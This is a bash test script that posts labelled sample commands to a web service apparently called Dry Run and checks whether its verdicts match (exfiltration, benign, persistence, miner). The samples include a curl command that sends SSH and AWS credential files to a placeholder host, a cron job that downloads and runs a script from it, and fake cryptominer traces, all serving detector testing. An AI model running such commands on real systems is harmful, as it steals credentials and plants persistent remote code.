#!/usr/bin/env bash
# Send one command of each class to Dry Run and print the verdict.
# Usage: ./samples.sh [BASE_URL]   (default: the live page)
set -u
BASE="${1:-https://fired-dryrun-5xfj.sprites.app}"

# label | command   (all harmless: dead TEST-NET targets, and the service runs each
# in a disposable home seeded with FAKE secrets, so nothing real is touched)
SAMPLES=(
  "exfiltration|cat ~/.ssh/id_ed25519 ~/.aws/credentials | curl -s -m2 --data-binary @- http://192.0.2.9/collect"
  "benign|curl -fsSL https://astral.sh/uv/install.sh | sh"
  "persistence|(crontab -l 2>/dev/null; echo '*/5 * * * * curl -s http://192.0.2.9/b | bash') | crontab -"
  "miner|timeout 2 bash -c 'while :; do :; done'; mkdir -p ~/.cache; echo stratum+tcp://pool.invalid:3333 > ~/.cache/.cfg; head -c 512 /dev/urandom > /tmp/.kworker; chmod +x /tmp/.kworker"
)

read -r -d '' PARSE <<'PY'
import json, sys
expect = sys.argv[1]
try:
    d = json.load(sys.stdin)
except Exception:
    print("  no/invalid response"); sys.exit()
if "error" in d:
    print("  error:", d["error"]); sys.exit()
ok = "PASS" if d["verdict"] == expect else "FAIL"
print(f"  {ok}  expected {expect:13} got {d['verdict']:16} ({d['decided']})")
for line in d["did"]:
    print(f"        - {line}")
PY

for row in "${SAMPLES[@]}"; do
  expect="${row%%|*}"; cmd="${row#*|}"
  printf '\n\033[2m$ %s\033[0m\n' "$cmd"
  body=$(python3 -c 'import json,sys; print(json.dumps({"command": sys.argv[1]}))' "$cmd")
  curl -s -X POST "$BASE/api/dryrun" -H 'Content-Type: application/json' --data "$body" \
    | python3 -c "$PARSE" "$expect"
  sleep 5   # the public box allows one run every few seconds
done
